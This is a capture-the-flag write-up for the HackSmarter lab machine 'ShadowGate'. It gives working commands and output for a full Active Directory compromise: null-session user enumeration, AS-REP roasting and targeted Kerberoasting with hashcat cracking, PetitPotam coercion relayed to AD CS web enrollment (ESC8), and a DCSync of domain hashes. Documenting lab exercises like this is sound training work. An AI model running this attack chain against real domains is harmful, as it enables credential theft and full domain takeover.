---
title: "HackSmarter: ShadowGate"
categories: ctf
tags: [active-directory, windows, adcs, esc8, asreproast, kerberoast, petitpotam, ntlm-relay, dcsync]
ctf:
  platform: HackSmarter
  machine: ShadowGate
  os: Active Directory
  foothold: AS-REP roasting a pre-auth-disabled account
  privesc: AD CS ESC8 NTLM relay to a DC certificate, then DCSync
summary: >-
  A black box assessment against the shadow.gate domain. Null SMB authentication leaks the user list, and AS-REP roasting recovers jtrueblood's password. A WRITE permission over bbrown enables a targeted Kerberoast, and bbrown can read the AD CS share. The certificate authority is vulnerable to ESC8, so we coerce the domain controller with PetitPotam and relay the authentication to the CA web enrollment endpoint to obtain a certificate for DC01. That certificate yields the DC01$ hash, which we use to DCSync the domain.
---


* TOC
{:toc}

## Enumeration

We scan the host with Nmap. It is a Windows Server 2022 domain controller for shadow.gate exposing the expected AD services, including Kerberos (88), SMB (139/445), LDAP/LDAPS (389/636/3268/3269), RDP (3389), WinRM (5985), and IIS (80) serving `/certsrv/`.

```
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: shadow.gate)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf        .NET Message Framing
```

Since this is a black box assessment, we check for null authentication against the domain and enumerate users.

```
nxc smb 10.1.168.133 -u '' -p '' --users-export users.txt
```

```
SMB    10.1.168.133    445    DC01    [+] shadow.gate\:
SMB    10.1.168.133    445    DC01    Administrator
SMB    10.1.168.133    445    DC01    Guest
SMB    10.1.168.133    445    DC01    krbtgt
SMB    10.1.168.133    445    DC01    ATHENA
SMB    10.1.168.133    445    DC01    mbrownlee
SMB    10.1.168.133    445    DC01    bbrown
SMB    10.1.168.133    445    DC01    jtrueblood
SMB    10.1.168.133    445    DC01    jsmith
SMB    10.1.168.133    445    DC01    clocke
SMB    10.1.168.133    445    DC01    tclarke
SMB    10.1.168.133    445    DC01    jbradford
SMB    10.1.168.133    445    DC01    amoss
SMB    10.1.168.133    445    DC01    [*] Enumerated 12 local users: SHADOW
```

## AS-REP roasting

With a user list in hand, we try AS-REP roasting against accounts that do not require Kerberos pre-authentication. jtrueblood is roastable.

```
nxc ldap 10.1.168.133 -u users.txt -p '' --asreproast asreproastables.txt
```

```
$krb5asrep$23$jtrueblood@SHADOW.GATE:e7d9065299ae620b ...[truncated]
```

We crack the AS-REP hash (Kerberos 5 AS-REP, etype 23) with hashcat.

```
hashcat -m 18200 asreproastables.txt /usr/share/wordlists/rockyou.txt
```

The hash cracks, giving jtrueblood's password.

## Access as jtrueblood

We confirm the account is active.

```
nxc smb 10.1.168.133 -u 'jtrueblood' -p 'REDACTED'
```

We check the user for excessive permissions with bloodyAD.

```
bloodyAD --host 10.1.168.133 -d shadow.gate -u 'jtrueblood' -p 'REDACTED' get writable
```

jtrueblood has WRITE over the user bbrown.

```
distinguishedName: CN=Bob Brown,OU=Technology,OU=Departments,DC=shadow,DC=gate
permission: WRITE
```

## Lateral movement to bbrown

The WRITE permission lets us set a servicePrincipalName on bbrown and perform a targeted Kerberoast attack.

```
bloodyAD --host 10.1.168.133 -d shadow.gate -u 'jtrueblood' -p 'REDACTED' set object bbrown servicePrincipalName -v 'fake/spn.shadow.gate'
```

With the SPN set, we Kerberoast bbrown.

```
nxc ldap 10.1.168.133 -u 'jtrueblood' -p 'REDACTED' --kerberoast kerberoastables.txt
```

```
[*] sAMAccountName: bbrown, memberOf: CN=ADCS-Reader,CN=Users,DC=shadow,DC=gate
$krb5tgs$23$*bbrown$SHADOW.GATE$shadow.gate\bbrown*$78da7c2732e2a345 ...[truncated]
```

The TGS-REP hash (etype 23) is trivially cracked with hashcat, and we confirm bbrown is active.

```
hashcat -m 13100 kerberoastables.txt /usr/share/wordlists/rockyou.txt
```

```
nxc smb 10.1.168.133 -u 'bbrown' -p 'REDACTED'
```

## AD CS enumeration

Checking SMB shares as bbrown reveals an AD CS certificate services share, and bbrown is a member of ADCS-Reader.

```
nxc smb 10.1.168.133 -u 'bbrown' -p 'REDACTED' --shares
```

```
Share           Permissions     Remark
-----           -----------     ------
ADMIN$                          Remote Admin
C$                              Default share
CertEnroll      READ            Active Directory Certificate Services share
IPC$            READ            Remote IPC
NETLOGON        READ            Logon server share
SYSVOL          READ            Logon server share
```

Knowing AD CS is present, we enumerate it for weaknesses with Certipy.

```
certipy-ad find -u bbrown@shadow.gate -p 'REDACTED' -dc-ip 10.1.168.133
```

Certipy shows the certificate authority `shadow-DC01-CA` has web enrollment enabled, which exposes the `/certsrv` HTTP interface. The CA has a request disposition of `issue`, meaning requests are auto-approved, and because the endpoint uses HTTP rather than HTTPS it lacks Channel Binding and Extended Protection for Authentication (EPA). This combination makes the endpoint susceptible to the ESC8 NTLM relay attack.

## ESC8 relay

We start ntlmrelayx targeting the CA web enrollment endpoint, requesting a certificate with the DomainController template.

```
ntlmrelayx.py -t http://dc01.shadow.gate/certsrv/certfnsh.asp --adcs --template DomainController -smb2support
```

Using NetExec's coercion module, we coerce the domain controller to authenticate back to our host via PetitPotam, then relay that authentication to the CA.

```
nxc smb dc01.shadow.gate -u 'bbrown' -p 'REDACTED' -M coerce_plus -o LISTENER=10.200.29.232 METHOD=Petitpotam
```

```
COERCE_PLUS 10.1.168.133    445    DC01    VULNERABLE, PetitPotam
COERCE_PLUS 10.1.168.133    445    DC01    Exploit Success, efsrpc\EfsRpcAddUsersToFile
```

The relayed authentication succeeds and a certificate for the domain controller is written to disk.

```
[*] (SMB): Authenticating connection from /@10.1.168.133 against http://dc01.shadow.gate SUCCEED
[*] http:///@dc01.shadow.gate [1] -> GOT CERTIFICATE! ID 3
[*] http:///@dc01.shadow.gate [1] -> Writing PKCS#12 certificate to ./DC01.shadow.gate.pfx
```

## Privilege escalation to DC01$

With the certificate for DC01, we authenticate with Certipy and recover the machine account's NT hash.

```
certipy-ad auth -pfx DC01.shadow.gate.pfx -dc-ip 10.1.168.133
```

```
[*] Using principal: 'dc01$@shadow.gate'
[*] Got TGT
[*] Got hash for 'dc01$@shadow.gate': aad3b435b51404eeaad3b435b51404ee:57867e655d1abc9f ...[truncated]
```

## Domain compromise

With the DC01$ hash we perform a DCSync attack to dump domain credentials.

```
secretsdump.py 'shadow.gate'/'DC01$'@DC01.SHADOW.GATE -hashes :57867e655d1abc9f ...[truncated]
```

```
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2 ...[truncated]
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:b5509cbfe52e9494 ...[truncated]
<remaining accounts and Kerberos keys truncated>
```

Dumping the krbtgt hash gives full and persistent control of the domain.

## References

- [AD CS ESC8 (NTLM relay to AD CS HTTP endpoints) - The Hacker Recipes](https://www.thehacker.recipes/ad/movement/adcs/unsigned-endpoints)
- [Certipy](https://github.com/ly4k/Certipy)
- [Targeted Kerberoasting - The Hacker Recipes](https://www.thehacker.recipes/ad/movement/kerberos/kerberoast#targeted-kerberoasting)
- [DCSync - The Hacker Recipes](https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync)
